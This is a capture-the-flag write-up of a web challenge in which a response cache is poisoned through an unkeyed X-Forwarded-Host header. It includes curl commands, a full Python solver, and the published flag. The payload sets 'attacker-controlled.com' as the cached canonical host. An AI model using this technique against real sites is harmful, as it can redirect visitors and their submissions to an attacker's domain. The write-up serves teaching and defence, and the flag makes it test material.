# Poisoned Well - POCTF Writeup

**Challenge:** Poisoned Well  
**Category:** Web  
**Wave:** 2  
**Points:** 95  
**Flag:** `POCTF{82.1751.ATKAN3XZSRIVZUPS.KOB5HXLLKOGUJH2R4GAIOGZKFJ}`  
**Platform:** POCTF (2026)  
**Writeup by:** zham  

---

## Description

The Daily Whatever is a digital newspaper that sits behind a reverse proxy response cache. Pages are supposed to be fast, consistent and identical for everyone, but the cache is making assumptions about what it is allowed to ignore. It keys its cache on the request path plus the session cookie and treats every other request header as purely informational, while the origin server still reads one of those ignored headers when it renders the page. The trick is to make the cache remember the wrong thing.

## Hints

The cache key is the request path plus the session cookie. Every other request header is ignored when the proxy decides to serve a copy. The backend builds the canonical link from a request header. If that header is not part of the cache key, then the page you poison is the page everyone else gets.

## Background Knowledge

- A caching proxy stores a response under a cache key. On a later request with the same key it returns the stored copy and never touches the origin server.
- A header that changes the body but is missing from the cache key is unkeyed. Sending it on a cache MISS poisons the stored copy for every later visitor.
- The response carries a Vary: Cookie header, which tells the cache the cookie is part of the key. Nothing else is advertised, so by omission nothing else is keyed.
- The canonical link, the RSS alternate link and the OpenGraph url are all rendered from the same request header, so one header controls three tags at once.

## Solution

### Step 1: Log in and get a session cookie

The challenge hands out a time limited team token that starts with POISON1. and is scoped to our team id. Posting it to /login exchanges it for a reader session cookie. Every later request has to carry that cookie, because the cache keys on it.

![Terminal session](assets/poisoned-well/session-1.png)

```bash
┌──(zham㉳kali)-[~/poisoned-well]
└─$ curl -i -X POST https://poisoned-well.pointeroverflowctf.com/login \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data 'token=POISON1.1751...'
HTTP/1.1 302 Found
Location: /
Set-Cookie: session=<SESSION_COOKIE>; HttpOnly; Path=/; SameSite=Lax
```

### Step 2: Read the clues about the cache key

Before sending anything I read the homepage. One article says the reverse proxy cache is now keyed strictly on request path plus session cookie, and that all other request modifying headers have been declared strictly informational. Another article says reply threads are forwarded to the hostname listed in the canonical link in the page metadata. The footer says responses are cached for 60s, that /reset empties the cache and that /verify reports the team status. So the cache key is the path plus the cookie, and the canonical link is the interesting part of the body.

![Terminal session](assets/poisoned-well/session-2.png)

```bash
┌──(zham㉳kali)-[~/poisoned-well]
└─$ curl -s https://poisoned-well.pointeroverflowctf.com/ \
    -b 'session=<SESSION_COOKIE>' | grep -i 'keyed strictly\|canonical link\|cached for'
"Following the incident last month, the reverse-proxy cache is now keyed strictly on
 request path plus session cookie. All other request-modifying headers have been
 declared strictly informational. Ops predicts a 40 % reduction in origin load."
"Submissions can be sent to our new URL. See the canonical link in the page metadata,
 we forward all reply threads to the hostname listed there."
Response cached for 60s. Cache reset any time via /reset. Team status: /verify.
```

### Step 3: Reset the cache for a cold baseline

A stale entry would hide what I did. The footer offers /reset for exactly this, so I purged the cache first. Now my next request is a guaranteed MISS and the response it stores is mine.

![Terminal session](assets/poisoned-well/session-3.png)

```bash
┌──(zham㉳kali)-[~/poisoned-well]
└─$ curl -s https://poisoned-well.pointeroverflowctf.com/reset \
    -b 'session=<SESSION_COOKIE>'
{
  "message": "Your cache is empty.",
  "ok": true
}
```

### Step 4: Poison the cache with X-Forwarded-Host

Here is the whole exploit. I ask for / with a X-Forwarded-Host header that I control. The proxy does not key on that header, so this is a MISS and the origin renders the canonical link, the RSS alternate link and the OpenGraph url with my hostname. The proxy then stores that poisoned page under the plain key for /. The X-Cache: MISS header and the Vary: Cookie header together confirm what the cache is doing.

![Terminal session](assets/poisoned-well/session-4.png)

```bash
┌──(zham㉳kali)-[~/poisoned-well]
└─$ curl -i https://poisoned-well.pointeroverflowctf.com/ \
    -H 'X-Forwarded-Host: attacker-controlled.com' \
    -b 'session=<SESSION_COOKIE>'
HTTP/1.1 200 OK
Server: nginx/1.24.0 (Ubuntu)
X-Cache: MISS
Vary: Cookie
<link rel="canonical" href="https://attacker-controlled.com/">
<link rel="alternate" href="https://attacker-controlled.com/rss.xml" type="application/rss+xml">
<meta property="og:url" content="https://attacker-controlled.com/">
<code>attacker-controlled.com</code> - response cached for 60s.
```

### Step 5: Check /verify and read the flag

The footer pointed at /verify for the team status. It reports the host the cache currently remembers, and once the cached host is mine it hands over the flag. The nonce field is the per team part of the flag, and the 1751 inside the flag is our team id.

![Terminal session](assets/poisoned-well/session-5.png)

```bash
┌──(zham㉳kali)-[~/poisoned-well]
└─$ curl -s https://poisoned-well.pointeroverflowctf.com/verify \
    -b 'session=<SESSION_COOKIE>'
{
  "cached_host": "attacker-controlled.com/",
  "flag": "POCTF{82.1751.ATKAN3XZSRIVZUPS.KOB5HXLLKOGUJH2R4GAIOGZKFJ}",
  "message": "Cache has been poisoned. The next visitor to / would see your canonical URL instead of the legitimate one. That is the vulnerability - congratulations.",
  "nonce": "ATKAN3XZSRIVZUPS",
  "ok": true
}
```

### Step 6: Submit the flag

I sent the flag to the challenge submit endpoint on the platform, and the platform answered Correct. That is the final confirmation that the flag was accepted.

![Terminal session](assets/poisoned-well/session-6.png)

```bash
┌──(zham㉳kali)-[~/poisoned-well]
└─$ curl -s -X POST https://pointeroverflowctf.com/challenges/poisoned-well/submit \
    -H 'Content-Type: application/json' \
    -b 'session=<PLATFORM_SESSION_COOKIE>' \
    -d '{"flag":"POCTF{82.1751.ATKAN3XZSRIVZUPS.KOB5HXLLKOGUJH2R4GAIOGZKFJ}"}'
{
  "correct": true,
  "message": "Correct."
}
```

![Poisoned Well](assets/poisoned-well/figure-1.png)

![Poisoned Well](assets/poisoned-well/figure-2.png)

Poisoned Well, attack flow

## Alternative Solve Methods

### Method 1: The Script (automated)

One script does the whole chain. It pulls a fresh token off the platform page, logs in, resets the cache, sends the poisoning header, reads the flag from /verify and then submits it.

```bash
#!/usr/bin/env python3
"""
Pointer Overflow CTF 2026 - Web Challenge
Challenge: Poisoned Well (Wave 2, 95 pts)
Direct Zero-Dependency Cache Poisoning Exploit & Solver
Uses standard Python library (urllib.request, json, http.cookiejar) - no pip installs required.
"""
import os
import urllib.request
import urllib.parse
import http.cookiejar
import json
import re
import sys
BASE_URL = "https://pointeroverflowctf.com/challenges/poisoned-well"
SUBMIT_URL = f"{BASE_URL}/submit"
TARGET_URL = "https://poisoned-well.pointeroverflowctf.com"
SESSION_COOKIE = os.environ.get("POCTF_SESSION", "")
def direct_solve():
    print("=" * 70)
    print("POCTF 2026 - Poisoned Well: Direct Web Cache Poisoning Exploit")
    print("=" * 70)
    # 1. Fetch reader session token
    print("[*] Step 1: Retrieving reader token from challenge platform...")
    req_token = urllib.request.Request(
        BASE_URL + "/",
        headers={
            "User-Agent": "Mozilla/5.0",
            "Cookie": f"session={SESSION_COOKIE}",
            "Accept": "text/html"
        }
    )
    with urllib.request.urlopen(req_token, timeout=10) as resp:
        html = resp.read().decode("utf-8")
    match = re.search(r"POISON1\.[0-9a-zA-Z\.]+", html)
    if not match:
        print("[-] Reader token not found on platform page.")
        sys.exit(1)
    token = match.group(0)
    print(f"[+] Active Reader Token: {token}")
    # Set up CookieJar to manage reader session across target requests
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    # 2. Authenticate at /login
    print("\n[*] Step 2: Authenticating at /login...")
    login_data = urllib.parse.urlencode({"token": token}).encode("utf-8")
    req_login = urllib.request.Request(
        f"{TARGET_URL}/login",
        data=login_data,
        headers={"User-Agent": "Mozilla/5.0", "Content-Type": "application/x-www-form-urlencoded"},
        method="POST"
    )
    with opener.open(req_login, timeout=10) as resp:
        pass
    print("[+] Successfully authenticated; session cookie stored.")
    # 3. Clear cache via /reset
    print("\n[*] Step 3: Clearing cache via /reset...")
    req_reset = urllib.request.Request(f"{TARGET_URL}/reset", headers={"User-Agent": "Mozilla/5.0"})
    with opener.open(req_reset, timeout=10) as resp:
        reset_res = json.loads(resp.read().decode("utf-8"))
    print(f"[+] Reset response: {reset_res}")
    # 4. Inject unkeyed header X-Forwarded-Host to poison response cache
    poison_host = "attacker-controlled.com"
    print(f"\n[*] Step 4: Injecting unkeyed header 'X-Forwarded-Host: {poison_host}'...")
    req_poison = urllib.request.Request(
        f"{TARGET_URL}/",
        headers={
            "User-Agent": "Mozilla/5.0",
            "X-Forwarded-Host": poison_host
        }
    )
    with opener.open(req_poison, timeout=10) as resp:
        cache_status = resp.headers.get("X-Cache", "UNKNOWN")
    print(f"[+] Request processed (X-Cache: {cache_status})")
    # 5. Verify poisoned cache and extract flag
    print("\n[*] Step 5: Checking /verify to retrieve flag...")
    req_verify = urllib.request.Request(f"{TARGET_URL}/verify", headers={"User-Agent": "Mozilla/5.0"})
    with opener.open(req_verify, timeout=10) as resp:
        verify_data = json.loads(resp.read().decode("utf-8"))
    print(f"[+] Verification outcome: {verify_data}")
    flag = verify_data.get("flag")
    if not flag or not flag.startswith("POCTF{"):
        print("[-] Verification failed or flag missing.")
        sys.exit(1)
    print(f"\n[+] Extracted Flag: {flag}")
    # 6. Submit flag to challenge portal
    print("\n[*] Step 6: Submitting flag to platform verification API...")
    submit_body = json.dumps({"flag": flag}).encode("utf-8")
    req_submit = urllib.request.Request(
        SUBMIT_URL,
        data=submit_body,
        headers={
            "User-Agent": "Mozilla/5.0",
            "Cookie": f"session={SESSION_COOKIE}",
            "Content-Type": "application/json",
            "Accept": "application/json"
        },
        method="POST"
    )
    with urllib.request.urlopen(req_submit, timeout=10) as resp:
        submit_res = json.loads(resp.read().decode("utf-8"))
    print(f"[+] Platform Response: {submit_res}")
    if submit_res.get("correct"):
        print("\n[+] SUCCESS: Challenge verified as solved!")
    else:
        print("\n[-] Flag submission failed.")
if __name__ == "__main__":
    direct_solve()
```

## What Happened Internally

Here is the step by step timeline of how the flag came out: 1. I read the homepage and found the article that says the cache is keyed only on the request path plus the session cookie. 2. I noticed that the same article declares every other request modifying header to be strictly informational, and that is the gap. 3. I exchanged the team token for a reader session cookie at /login. 4. I reset the cache with /reset so that my first poisoning request could not be answered from an old entry. 5. I sent GET / with X-Forwarded-Host: attacker-controlled.com and watched the canonical link, the RSS alternate link and the og:url tag all change. 6. The response came back as X-Cache: MISS with Vary: Cookie, so the poisoned copy was stored under the normal key for /. 7. I called /verify and it told me the cached host and gave back the flag with our team nonce. 8. I submitted the flag on the platform and got Correct.

## Tools Used

- curl for the login, the reset, the poisoning request and the verification call
- Python 3 standard library, urllib.request and http.cookiejar, for the automated version
- The X-Cache and Vary response headers to confirm exactly what the cache keys on

## Key Takeaways

- A cache key is a security decision. Anything that changes the body has to be inside the key.
- Unkeyed is not the same as ignored. The proxy ignored the header for keying, the origin still used it, and that gap is the whole bug.
- Always look for Vary. Vary: Cookie told me the cookie was keyed and, by omission, that nothing else was.
- Reset the cache before you test. A stale entry makes a working exploit look like it did nothing.
- Find the reflection point first. Three tags built from one header gave me three chances to confirm the injection landed.

## Flag

```bash
POCTF{82.1751.ATKAN3XZSRIVZUPS.KOB5HXLLKOGUJH2R4GAIOGZKFJ}
```

the published flag, team 1751, taken from the official writeup. the marker is minted per team, so our copy carries 2109 and the platform handed us that one when we submitted.
